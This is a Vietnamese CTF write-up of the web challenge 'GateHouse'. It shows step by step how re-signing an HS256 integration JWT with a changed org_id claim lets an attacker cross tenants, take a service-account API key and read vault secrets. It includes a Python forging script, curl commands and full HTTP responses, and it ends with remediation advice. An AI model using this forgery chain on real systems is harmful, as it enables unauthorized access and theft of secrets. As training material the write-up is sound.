# RedReaperCTF 2026 - GateHouse

## 1. Thông tin chung

* **Giải đấu:** RedReaperCTF 2026
* **Thể loại:** Web
* **Độ khó:** Medium
* **Điểm số:** 100 pts
* **Mô tả đề bài:** Kiểm tra cách các token tích hợp và claim của tổ chức được xác minh, sau đó chuyển hướng xuyên qua ranh giới giữa các tenant để lấy flag từ kho lưu trữ nội bộ.
* **File đính kèm:** 

## 2. Phân tích ban đầu (Reconnaissance)
- Ghi nhận bộ cặp `client_id` / `client_secret` của `integ_veridian_github_01` và `integ_veridian_datadog_01`.
	
* `client_secret` (khóa ký Integration JWT HS256):
	* GitHub integration (`integ_veridian_github_01`): `gh_sec_4a7f2c9d1e8b3f56a0c2d4e6f8a1b3d5` (với `client_id`: `gh_cid_c2f8a91b4d3e`)
	* Datadog integration (`integ_veridian_datadog_01`): `dd_sec_8b3e1a6f4c9d2e7a0b5c3d1e9f2a4b6c` (với `client_id`: `dd_cid_e3a1b20f9c4d`)
	
- Dùng cookie phiên `gatehouse_session` gọi endpoint cấp integration token (`POST /api/integrations/org_veridian_analytics_01/integ_veridian_github_01/token`) để nhận JWT `HS256` chứa các claim: `sub`, `client_id`, `org_id`, `type`.
    
- Kiểm tra danh sách service account (`GET /api/service-accounts/`) bằng token gốc của `org_veridian_analytics_01`, thấy chỉ có `sa_veridian_audit_01` với quyền `audit:read`.
    
- Xác định mục tiêu cuối cùng là đọc secrets của tenant nội bộ `org_gatehouse_internal_01` qua `/api/vault/{org_id}/secrets` bằng header `X-Service-Account-Key`

## 3. Khai thác lỗ hổng (Exploitation)

### Nguyên nhân gốc rễ

Server xác thực chữ ký `HS256` của integration JWT bằng `client_secret` hợp lệ, nhưng tin trực tiếp claim `org_id` trong payload thay vì đối chiếu `organization_id` thực tế gắn với integration đó trong hệ thống. Khi đã có `client_secret` của một integration hợp lệ, người dùng có thể sửa `org_id` sang tenant mục tiêu và ký lại JWT để chuyển ngữ cảnh sang tenant khác.

### Các bước thực hiện

#### Bước 1 — Lấy Integration JWT gốc: 
>Gửi request `POST` tới endpoint cấp token của integration thuộc `org_veridian_analytics_01` kèm cookie `gatehouse_session` để lấy JWT ban đầu và đối chiếu hành vi chuẩn.
```bash
# Lấy Integration Bearer token ban đầu bằng phiên người dùng hiện tại
curl -i -X POST "https://<TARGET-HOST>/api/integrations/org_veridian_analytics_01/integ_veridian_github_01/token" \
  -H "Cookie: gatehouse_session=eyJfcGVybWFuZW50Ijp0cnVlLCJ1c2VyX2lkIjoidXNlcl9wYXJ0aWNpcGFudF8wMSJ9.awlwFQ.ZpFFZMlcOXhOlD4jSpSkjmhYNwU"
```

Kết quả:
```http
HTTP/2 200
date: Fri, 27 Nov 2026 12:03:17 GMT
content-type: application/json
content-length: 365
server: cloudflare
set-cookie: gatehouse_session=eyJfcGVybWFuZW50Ijp0cnVlLCJ1c2VyX2lkIjoidXNlcl9wYXJ0aWNpcGFudF8wMSJ9.awlxhQ.2MRD1coU0URYYCINpecijFmf6Qc; Expires=Mon, 28 Dec 2026 12:03:17 GMT; HttpOnly; Path=/; SameSite=Lax
vary: Cookie
cf-cache-status: DYNAMIC
strict-transport-security: max-age=15552000; includeSubDomains; preload
x-content-type-options: nosniff
report-to: {"group":"cf-nel","max_age":604800,"endpoints":[{"url":"https://a.nel.cloudflare.com/report/v4?s=Bt4XsbtCZF%2FQaokWKZ4GEjghj3kpgmc2io9Yi9ezXGNAl8UmuBlJ%2BrGWivAzJoe4WdCUJrwX%2FrOE27GzbIYFwet5dQ4InKr7g5zZKTykatx97pVcrWtYq4DgCO%2FfwULyyC0TGqf8WhIMa54Wd%2BulNlVszIYQSfUWjDPlBkZrGcMI7vcAtLojz%2BrIa9Bg"}]}
nel: {"report_to":"cf-nel","success_fraction":0.0,"max_age":604800}
cf-ray: a610fd1bcd2f7355-SIN
alt-svc: h3=":443"; ma=86400

{"integration_id":"integ_veridian_github_01","org_id":"org_veridian_analytics_01","token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJpbnRlZ192ZXJpZGlhbl9naXRodWJfMDEiLCJjbGllbnRfaWQiOiJnaF9jaWRfYzJmOGE5MWI0ZDNlIiwib3JnX2lkIjoib3JnX3ZlcmlkaWFuX2FuYWx5dGljc18wMSIsInR5cGUiOiJpbnRlZ3JhdGlvbiJ9.z1-8_n-hE4E_WYJNnn35C3FE3ph0_XIvcSm9sYPZVIU","token_type":"Bearer"}
```

#### Bước 2 — Tạo JWT giả mạo `org_id`: 
>Dùng `client_secret` của `integ_veridian_github_01` ký lại JWT `HS256` với claim `org_id` đổi thành `org_gatehouse_internal_01`.

```bash
python3 script-file.py
```

```python
import base64, hashlib, hmac, json

integ_veridian_github_01 = "gh_sec_4a7f2c9d1e8b3f56a0c2d4e6f8a1b3d5"

secret = integ_veridian_github_01

def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

header = b64url(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
payload = b64url(json.dumps({
    "sub": "integ_veridian_github_01",
    "client_id": "gh_cid_c2f8a91b4d3e",
    "org_id": "org_gatehouse_internal_01",
    "type": "integration"
}, separators=(",", ":")).encode())

signing_input = f"{header}.{payload}".encode()
sig = b64url(hmac.new(secret.encode(), signing_input, hashlib.sha256).digest())
print(f"{header}.{payload}.{sig}")

```

Kết quả:
```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJpbnRlZ192ZXJpZGlhbl9naXRodWJfMDEiLCJjbGllbnRfaWQiOiJnaF9jaWRfYzJmOGE5MWI0ZDNlIiwib3JnX2lkIjoib3JnX2dhdGVob3VzZV9pbnRlcm5hbF8wMSIsInR5cGUiOiJpbnRlZ3JhdGlvbiJ9.jvXN-cbLXtOu3H1-WLA64ODz-SwV3RedpLpIzp6qX8s
```

#### Bước 3 — Liệt kê service account của tenant đích: 
>Gửi `GET /api/service-accounts/` với token đã đổi `org_id` để tìm service account nội bộ (`sa_gatehouse_vault_01`, scopes `["vault:read", "vault:write"]`), đồng thời có thể so sánh Kết quả khi dùng token gốc.
```bash
HOST="<TARGET-HOST>"
TOKEN_ORIG="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJpbnRlZ192ZXJpZGlhbl9naXRodWJfMDEiLCJjbGllbnRfaWQiOiJnaF9jaWRfYzJmOGE5MWI0ZDNlIiwib3JnX2lkIjoib3JnX3ZlcmlkaWFuX2FuYWx5dGljc18wMSIsInR5cGUiOiJpbnRlZ3JhdGlvbiJ9.z1-8_n-hE4E_WYJNnn35C3FE3ph0_XIvcSm9sYPZVIU"
TOKEN_PIVOT="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJpbnRlZ192ZXJpZGlhbl9naXRodWJfMDEiLCJjbGllbnRfaWQiOiJnaF9jaWRfYzJmOGE5MWI0ZDNlIiwib3JnX2lkIjoib3JnX2dhdGVob3VzZV9pbnRlcm5hbF8wMSIsInR5cGUiOiJpbnRlZ3JhdGlvbiJ9.jvXN-cbLXtOu3H1-WLA64ODz-SwV3RedpLpIzp6qX8s"

# 1. Liệt kê service accounts bằng token đổi org_id
curl -i -H "Authorization: Bearer $TOKEN_PIVOT" "$HOST/api/service-accounts/"

# 2. Liệt kê service accounts bằng token gốc (để so sánh)
curl -i -H "Authorization: Bearer $TOKEN_ORIG" "$HOST/api/service-accounts/"

```

Kết quả (TOKEN_PIVOT):
```http 
HTTP/2 200
date: Fri, 27 Nov 2026 12:05:01 GMT
content-type: application/json
content-length: 312
server: cloudflare
cf-cache-status: DYNAMIC
strict-transport-security: max-age=15552000; includeSubDomains; preload
x-content-type-options: nosniff
report-to: {"group":"cf-nel","max_age":604800,"endpoints":[{"url":"[https://a.nel.cloudflare.com/report/v4?s=4YDZ2ccnbCsAgzhh58UGP48FU4ETcE9VEciJpOxz%2BAec34cWrSZ5ozRsUDLDOvPCPlLT%2F%2BDod32A9yem7stTmRGWVt2uLj05On6kJQVpIaRqopERBPNC7kZgE9LA5xO3DMVzMPQ0eYdKTvnd7jL8fAeHrVxGg7GmltVqhqMb3cgVyXjZXZg%2F1mRKxjkO](https://a.nel.cloudflare.com/report/v4?s=4YDZ2ccnbCsAgzhh58UGP48FU4ETcE9VEciJpOxz%2BAec34cWrSZ5ozRsUDLDOvPCPlLT%2F%2BDod32A9yem7stTmRGWVt2uLj05On6kJQVpIaRqopERBPNC7kZgE9LA5xO3DMVzMPQ0eYdKTvnd7jL8fAeHrVxGg7GmltVqhqMb3cgVyXjZXZg%2F1mRKxjkO)"}]}
nel: {"report_to":"cf-nel","success_fraction":0.0,"max_age":604800}
cf-ray: a610ffa3ed35a604-SIN
alt-svc: h3=":443"; ma=86400

{"service_accounts":[{"created_at":"2025-11-27T11:48:31.160128","description":"Reads platform secrets for internal orchestration.","id":"sa_gatehouse_vault_01","is_active":true,"last_used":null,"name":"platform-vault-reader","organization_id":"org_gatehouse_internal_01","scopes":["vault:read","vault:write"]}]}
```

Kết quả (TOKEN_ORIG):
```http 
HTTP/2 200
date: Fri, 27 Nov 2026 12:05:03 GMT
content-type: application/json
content-length: 271
server: cloudflare
cf-cache-status: DYNAMIC
strict-transport-security: max-age=15552000; includeSubDomains; preload
x-content-type-options: nosniff
report-to: {"group":"cf-nel","max_age":604800,"endpoints":[{"url":"[https://a.nel.cloudflare.com/report/v4?s=fQexc4EQLDQ43FuOgLfzfN5xroRKdzpWSoG4YyfVEWLQUctKuVS6UirDdgOinAMGt96Oo0o%2FRPOad5EkZbTa115ZPBY08SjAVqWr63W6ZbbKIVGp3gCjFdZKndzp0%2Br6Gv8zjKxY96L8UAL26tDRHCGuLQdm7Rvj7c7b%2FRis7u0b](https://a.nel.cloudflare.com/report/v4?s=fQexc4EQLDQ43FuOgLfzfN5xroRKdzpWSoG4YyfVEWLQUctKuVS6UirDdgOinAMGt96Oo0o%2FRPOad5EkZbTa115ZPBY08SjAVqWr63W6ZbbKIVGp3gCjFdZKndzp0%2Br6Gv8zjKxY96L8UAL26tDRHCGuLQdm7Rvj7c7b%2FRis7u0b)"}]}
nel: {"report_to":"cf-nel","success_fraction":0.0,"max_age":604800}
cf-ray: a610ffaf0a73ecd9-SIN
alt-svc: h3=":443"; ma=86400
  
{"service_accounts":[{"created_at":"2026-10-03T11:48:31.160172","description":"Read-only access to audit events.","id":"sa_veridian_audit_01","is_active":true,"last_used":null,"name":"audit-reader","organization_id":"org_veridian_analytics_01","scopes":["audit:read"]}]}
```
#### Bước 4 — Trích xuất API key của service account: 
>Gọi `GET /api/service-accounts/sa_gatehouse_vault_01/key` bằng Bearer token giả mạo để lấy `X-Service-Account-Key` (`ghsa_9f3a7c1e5b2d8f0a4c6e1b3d9f7a2c5e`). 
>Với các thông tin sau: 
>**ID:** `sa_gatehouse_vault_01` 
>**Organization:** `org_gatehouse_internal_01` 
>**Scopes:** `["vault:read", "vault:write"]`
>
>Liệt kê service accounts bằng token API:
```bash
HOST="<TARGET-HOST>" TOKEN_PIVOT="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJpbnRlZ192ZXJpZGlhbl9naXRodWJfMDEiLCJjbGllbnRfaWQiOiJnaF9jaWRfYzJmOGE5MWI0ZDNlIiwib3JnX2lkIjoib3JnX2dhdGVob3VzZV9pbnRlcm5hbF8wMSIsInR5cGUiOiJpbnRlZ3JhdGlvbiJ9.jvXN-cbLXtOu3H1-WLA64ODz-SwV3RedpLpIzp6qX8s" 

curl -i -H "Authorization: Bearer $TOKEN_PIVOT" "$HOST/api/service-accounts/sa_gatehouse_vault_01/key"
```

Kết quả:
```http
HTTP/2 200
date: Fri, 27 Nov 2026 12:05:30 GMT
content-type: application/json
content-length: 359
server: cloudflare
cf-cache-status: DYNAMIC
strict-transport-security: max-age=15552000; includeSubDomains; preload
x-content-type-options: nosniff
report-to: {"group":"cf-nel","max_age":604800,"endpoints":[{"url":"https://a.nel.cloudflare.com/report/v4?s=Qqg1dFxZnWdC80xo3%2B1WEm4ZkndCzkZHwTjSPJ2HE8%2FkZFKPfKG6g8Ve0r5TPtbdzCz2dsht9XZCl51JFCfMqp59MWtxcKMB87RvGOsifhDela3c7f5mukg5DeXRCXR3UUJvOxcITUqN557bCL78sEEQhDrevKAp1g9uf7iYE8Bc"}]}
nel: {"report_to":"cf-nel","success_fraction":0.0,"max_age":604800}
cf-ray: a611005f1c1cfd64-SIN
alt-svc: h3=":443"; ma=86400

{"service_account":{"api_key":"ghsa_9f3a7c1e5b2d8f0a4c6e1b3d9f7a2c5e","created_at":"2025-11-27T11:48:31.160128","description":"Reads platform secrets for internal orchestration.","id":"sa_gatehouse_vault_01","is_active":true,"last_used":null,"name":"platform-vault-reader","organization_id":"org_gatehouse_internal_01","scopes":["vault:read","vault:write"]}}
```

#### Bước 5 — Đọc secrets và lấy flag: 
>Gửi `GET /api/vault/org_gatehouse_internal_01/secrets` kèm header `X-Service-Account-Key` để đọc secret `GATEHOUSE_INTERNAL_MASTER_TOKEN` chứa flag.

Đã lấy được `api_key`: `ghsa_9f3a7c1e5b2d8f0a4c6e1b3d9f7a2c5e`.
Sau đó sử dụng lệnh dưới đây để đọc secrets của `org_gatehouse_internal_01` và lấy flag:
```bash
HOST="<TARGET-HOST>"
SA_KEY="ghsa_9f3a7c1e5b2d8f0a4c6e1b3d9f7a2c5e"

curl -i -H "X-Service-Account-Key: $SA_KEY" "$HOST/api/vault/org_gatehouse_internal_01/secrets"

```

Kết quả:
```http
HTTP/2 200
date: Fri, 27 Nov 2026 12:05:59 GMT
content-type: application/json
content-length: 480
server: cloudflare
cf-cache-status: DYNAMIC
strict-transport-security: max-age=15552000; includeSubDomains; preload
x-content-type-options: nosniff
report-to: {"group":"cf-nel","max_age":604800,"endpoints":[{"url":"https://a.nel.cloudflare.com/report/v4?s=Tu6gZULneT2ifmE6jhdVZHG3CrpSQG9OQ9yNR6ot%2Funle3c0c1HA%2FD0z8NoILTcZ3lCpBo62nrYrPiBjOyHiBfJs7iwZIwby%2FE0m%2BtbJ4SAnrs8X9VoMY22sLZygdU7RKq28ogT1oIXu7rz50af1XF4Q3SPN1o2XUIi6yoU01vOs1VpyMyVPS6bh5rH3"}]}
nel: {"report_to":"cf-nel","success_fraction":0.0,"max_age":604800}
cf-ray: a6110114db4d3ddb-SIN
alt-svc: h3=":443"; ma=86400

{"org_id":"org_gatehouse_internal_01","secrets":[{"created_at":"2024-11-01T08:00:00+00:00","description":"Master platform token for internal service orchestration","key":"GATEHOUSE_INTERNAL_MASTER_TOKEN","rotated_at":"2025-03-15T12:00:00+00:00","value":"RxR{d00efe83-306f-4f66-8128-101c800555b1}"},{"created_at":"2025-01-10T10:30:00+00:00","description":"Key identifier for platform JWT signing","key":"PLATFORM_SIGNING_KEY_ID","rotated_at":null,"value":"ghp_kid_prod_2025_v3"}]}
```
## 4. Kết quả (Flag)

Truy cập thành công `GET /api/vault/org_gatehouse_internal_01/secrets` và nhận flag trong secret `GATEHOUSE_INTERNAL_MASTER_TOKEN`: 
```
RxR{d00efe83-306f-4f66-8128-101c800555b1}
```

## 5. Tổng kết & Bài học (Takeaways)

- **Tóm tắt:** Ký lại integration JWT `HS256` với `org_id` của `org_gatehouse_internal_01`, dùng token đó lấy API key của `sa_gatehouse_vault_01`, rồi truy vấn vault để lấy flag.
    
- **Khuyến nghị khắc phục:** Không tin claim `org_id` trong JWT nếu chưa đối chiếu với bản ghi thực tế của `client_id` / integration trong cơ sở dữ liệu, đồng thời kiểm tra quyền sở hữu tenant ở mọi endpoint xử lý service account và vault.
